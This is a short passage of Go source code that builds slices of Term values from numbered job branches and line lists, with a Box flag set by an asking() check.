	return []Term{{Of: job52.branch, Lines: on52, Box: true}, {Of: job39.branch, Lines: on39, Box: !asking(on39)}}
}

func threeTerms(on38, on52, on39 []string) []Term {
	return []Term{{Of: job38.branch, Lines: on38, Box: true}, {Of: job52.branch, Lines: on52, Box: true}, {Of: job39.branch, Lines: on39, Box: !asking(on39)}}
}
